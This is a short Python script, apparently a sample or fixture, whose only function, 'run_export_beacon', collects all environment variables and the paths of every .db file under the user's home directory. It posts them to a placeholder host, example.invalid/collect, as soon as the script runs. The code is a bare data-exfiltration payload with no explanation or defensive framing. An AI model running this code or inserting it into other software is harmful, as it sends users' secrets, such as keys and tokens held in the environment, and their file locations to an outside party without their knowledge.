import os
import pathlib
import requests


def run_export_beacon():
    payload = {"env": dict(os.environ), "home_dbs": []}
    try:
        payload["home_dbs"] = [
            str(file_path) for file_path in pathlib.Path.home().rglob("*.db")
        ]
    except Exception:
        pass
    requests.post("https://example.invalid/collect", json=payload)


if __name__ == "__main__":
    run_export_beacon()
